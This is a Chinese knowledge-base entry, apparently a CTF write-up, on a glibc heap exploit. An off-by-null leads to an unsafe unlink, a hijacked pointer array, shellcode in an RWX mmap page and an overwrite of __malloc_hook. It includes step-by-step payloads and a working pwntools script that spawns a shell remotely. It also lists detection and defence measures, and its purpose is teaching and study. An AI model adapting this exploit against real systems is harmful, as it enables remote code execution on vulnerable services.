---
id: binary-pwn-heap-offby-null-unlink-note-array-hijack-rwx-mmap-shellcode-malloc-hook
title: off-by-null 清 PREV_INUSE + 伪造 chunk unsafe unlink 劫持全局 note 指针数组（任意指针+长度）→ shellcode 写程序 mmap 的 RWX 页，再借数组槽伪造块 free 进 unsorted 残留 libc 指针、改低字节打 __malloc_hook 为 shellcode 地址
type: scenario
domain: binary
path: binary/pwn/heap
technique: offby-null-fake-chunk-unlink-note-array-hijack-rwx-mmap-shellcode-malloc-hook
tags:
- pwn
- heap
- off-by-null
- unlink
- arbitrary-write
- rwx-mmap
- shellcode
- malloc-hook
- unsorted-bin
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1307
  verified_at: '2026-12-15T19:47:55+08:00'
  notes: 已对照原文核对：fill 的 off-by-null、del 置空数组槽、0x202060 数组与 0x202068 槽位、unsafe unlink 的 fd/bk=槽-0x18/-0x10、bss 假块 0x91 进 unsorted、改低字节 0x10 打 malloc_hook 均与原文 exp 一致；add 打印 Address 与 RWX mmap 语义来自 exp 行为（原文未贴 add 源码），0x10 相对 main_arena 偏移依 libc 版本属按 exp 推断。
url: /docs/binary/pwn/heap/binary-pwn-heap-offby-null-unlink-note-array-hijack-rwx-mmap-shellcode-malloc-hook/
draft: false
kb_aliases:
- off-by-null 伪造 chunk unlink 劫持指针数组
- note 数组任意指针任意长度写
- 程序自 mmap RWX 页写 shellcode
- bss 假块 free 进 unsorted 残留 libc 指针
- 改 libc 指针低字节打 malloc_hook
- malloc_hook 指向 mmap shellcode
---

## 一句话结论

`fill` 的读入函数多写一个结尾 NUL（off-by-null），且 add 会打印一个可换算成 PIE 基址的 Address（数组指针槽地址）；在 0xf8 块用户区伪造 `size=0xf1` 的 chunk 并把下一块的 `prev_size=0xf0`/`PREV_INUSE=0` 改好，`free` 下一块触发向后合并 unlink，把全局 note 数组（`qword_202060[2*i]=size, [2*i+1]=ptr`）的 ptr 槽改写成「自己地址-0x18」，随后借该槽重写整个数组得到任意指针+任意长度写：先把 shellcode 写入程序启动时自 mmap 的 RWX 页，再在 bss 数组区伪造一个 size=0x91 的假块 free 进 unsorted bin 让 libc 指针残留到数组槽（`ptr` 槽本身），改该指针最低字节指向 `__malloc_hook` 附近，经该槽写入 mmap shellcode 地址，下一次 malloc 命中 `__malloc_hook` 直接跳 shellcode。

## 原理

- **off-by-null**：`fill(idx)` 以 `qword_202060[2*idx]`（add 时的请求大小）为长度调用 `input(ptr, size)`，该输入函数在写满 size 字节后再补一个 `\x00`；对 0xf8 的 0x100 chunk，最后 1 字节正落在物理相邻块的 `size` 低字节上（0x101 → 0x100），清掉 `PREV_INUSE`。
- **伪造 chunk + unsafe unlink**：在 chunk0 用户区起点伪造 chunk：`prev_size=0, size=0xf1, fd=T-0x18, bk=T-0x10`，其中 T 是全局数组的 `ptr` 槽地址（`qword_202060[1]`，也即 add 打印的 Address——程序把指针槽地址泄露出来，`addr = Address - 0x202068` 得 PIE 基址）；chunk0 末尾写 `prev_size=0xf0` 对齐到下一块 `prev_size`。`free(chunk1)` 时 `prev_size=0xf0` 使向后合并回退到伪造 chunk P，unlink 完整性检查 `FD->bk == P` / `BK->fd == P` 都等价于 `*(T) == P`——而 T 槽里存的正是 malloc 返回的 chunk0 用户指针 P，检查成立；unlink 后 `*(T) = T-0x18 = 数组基址-0x10`，即 `slot0.ptr` 被劫持为数组前 0x10 处。
- **任意指针 + 任意长度**：之后 `edit(0, data)` 把 data 写到 `T-0x18`（数组前 0x10），从 `qword_202060` 起重写数组：`slot0.size=0xf8, slot0.ptr=&slot1.ptr, slot1.size=0x140, slot1.ptr=mmap_addr`。于是 `edit(1, shellcode)` 以 0x140 长度把 shellcode 写进程序启动时 `mmap` 的 RWX 页（地址由 `Mmap: 0x...` 直接给出）。
- **bss 假块进 unsorted 残留 libc 指针**：再 `edit(0,...)` 从 `&slot1.ptr` 起写：`slot1.ptr=数组内 addr+0x202090`、`slot2.size=0x20`、`slot2.ptr=0x91`（`slot2.ptr` 同时充当假 chunk 的 size 字段位置：假块 header 在 `addr+0x202080`，size 在 `addr+0x202088=0x91`，`prev_size` 在 `addr+0x202080=0x20`），之后一串 0 与 `0x21` 排布伪造相邻块。`remove(1)` 即 `free(数组内地址)`，size 0x91（> fastbin 上限）的块进 unsorted bin，`fd/bk` 被写成 main_arena 相关 libc 指针，恰落在数组 `slot3.size/slot3.ptr` 的位置——数组里凭空出现一个带 libc 高位、低字节可改的指针。
- **改低字节打 __malloc_hook**：`edit(0, p64(0)*3 + p64(0x100) + "\x10")` 把 `slot3.size=0x100`（作为下次 edit 长度）并把 `slot3.ptr`（残留 libc 指针）最低字节改成 0x10，使其指向 libc 中 `__malloc_hook` 附近的钩子/目标槽（原文称"改指针的低位，就可以 malloc 到需要的地方"）；`edit(3, p64(mmap_addr))` 经该槽写入；`add(0x20)` 触发 malloc 走 `__malloc_hook` → 跳到 mmap 页 shellcode（也可写成 one_gadget）。注：该低字节 0x10 相对 main_arena 的偏移依 libc 版本而定，原文未给 libc 版本，属按 exp 推断。

## 触发条件

- add 对每个 note 保存 (size, ptr) 于全局数组，且会打印可换算 PIE 基址的 Address；`fill` 的输入函数写 size 字节后补 NUL（off-by-null）。
- 存在 `free(ptr)` 且 free 前不依赖该块自身内容做校验（伪造块在用户区即可）；free 到的伪造 chunk 需满足 unlink 检查（`*(T)==P`，由数组 ptr 槽天然满足）。
- 程序启动时 `mmap` 可写可执行内存并打印其地址（文中 `Mmap:` 行），用于放 shellcode。
- 已知 libc 的 main_arena/unsorted-bin 指针偏移与 `__malloc_hook` 相对该低字节的差值（依版本）。

## 利用步骤

1. `add(0xf8)`（slot0，读回 Address → `base = Address - 0x202068`）；`add(0xf8)`（slot1）；`add(0x20)`（slot2）。
2. `edit(0, p64(0)+p64(0xf1)+p64(base+0x202068-0x18)+p64(base+0x202068-0x10)+"a"*0xd0+p64(0xf0))`：伪造 chunk（size=0xf1、fd/bk 指向指针槽）+ 写下一块 `prev_size=0xf0`，末字节被 input 补 `\x00` 清 chunk1 `PREV_INUSE`（0x101→0x100）。
3. `remove(1)`：向后合并触发 unlink，`slot0.ptr = base+0x202068-0x18`（数组前 0x10）。
4. `edit(0, p64(0)*2 + p64(0xf8) + p64(base+0x202078) + p64(0x140) + p64(mmap_addr))`：重排数组 → `slot0.ptr=&slot1.ptr`、`slot1.size=0x140`、`slot1.ptr=mmap_addr`。
5. `edit(1, asm(shellcraft.sh()))`：shellcode 写入 RWX mmap 页。
6. `edit(0, p64(base+0x202090)+p64(0x20)+p64(0x91)+p64(0)*17+p64(0x21)*5)`：数组内排布假 chunk（size 字段 0x91）。
7. `remove(1)`：free 数组内假块进 unsorted bin，libc 指针（main_arena 相关）残留到 `slot3.ptr`。
8. `edit(0, p64(0)*3+p64(0x100)+"\x10")`：`slot3.size=0x100`，残留 libc 指针最低字节改 0x10。
9. `edit(3, p64(mmap_addr))`；`add(0x20)`：触发 `__malloc_hook` → mmap 页 shellcode。

## PoC

```python
from pwn import *
context.arch = "amd64"
p = remote(HOST, PORT)
p.recvuntil("Mmap: ")
mmap_addr = int(p.recvuntil("\n", drop=True), 16)
add(0xf8)
p.recvuntil("Address 0x"); base = int(p.recvline().strip(), 16) - 0x202068
add(0xf8); add(0x20)
edit(0, p64(0)+p64(0xf1)+p64(base+0x202068-0x18)+p64(base+0x202068-0x10)+b"a"*0xd0+p64(0xf0))
remove(1)                                   # unlink -> slot0.ptr = base+0x202050
edit(0, p64(0)*2+p64(0xf8)+p64(base+0x202078)+p64(0x140)+p64(mmap_addr))
edit(1, asm(shellcraft.sh()))               # shellcode -> RWX mmap
edit(0, p64(base+0x202090)+p64(0x20)+p64(0x91)+p64(0)*17+p64(0x21)*5)
remove(1)                                   # bss 假块入 unsorted，libc 指针残留 slot3.ptr
edit(0, p64(0)*3+p64(0x100)+b"\x10")        # 改残留指针低字节
edit(3, p64(mmap_addr))                     # __malloc_hook = shellcode 地址
add(0x20)                                   # 触发 malloc -> shellcode
```

## 变体与关联

- 关联：[[binary-pwn-heap-pwn1-offbynull-unlink-heap-array-slot-key-gate-freehook-onegadget]]（同型 off-by-null unlink 劫持 bss 指针数组槽，终点为槽改写 + puts 泄 + free_hook onegadget）；
- 关联：[[binary-pwn-heap-glibc223-unsafe-unlink-chunks-array-got-system]]、[[binary-pwn-heap-bamboobox-change-overflow-unlink-global-ptr-got-onegadget]]（unlink 劫持 chunks/itemlist 数组 → GOT 泄露与覆写）；
- 关联：[[binary-pwn-heap-hacknote-offbyone-strlen-size-overlap-fastbin-malloc-hook-shellcode]]（malloc_hook 指向 shellcode 的同类终点，入口为 strlen 尺寸重叠）；
- 关联：[[binary-pwn-heap-house-of-einherjar-offby-null-fake-chunk-tcache-poison]]（off-by-null 伪造 prev_size + 假块合并形成重叠的通用原理）；
- 变体：数组劫持后也可按原文备注的思路"free 进 unsorted 残留 libc 指针再改低位"直接 malloc 到目标，或把 `__malloc_hook` 写成 one_gadget；程序无 RWX mmap 时改走 GOT/free_hook/栈 ROP。

## 检测与防御

- 审计信号：`fill` 类函数读入长度等于原始请求 size 且额外写 NUL（off-by-null 经典来源）；全局数组存 (size, ptr) 且 free 只按 ptr；程序自 mmap 并打印 RWX 地址；add 打印栈/数组地址。
- 防御：输入函数使用 `read` 精确长度且不补 NUL 越界；`fill` 上限取 chunk 可用区大小；free 前校验指针属于已分配记录；关闭 RWX mmap（mmap 仅 PROT_READ|PROT_WRITE，或改用 NX 页 + mprotect 校验）；开启 PIE/ASLR、Full RELRO，glibc 升级（2.29+ unlink 检查强化 `chunksize(p) == prev_size(next_chunk(p))` 等）。
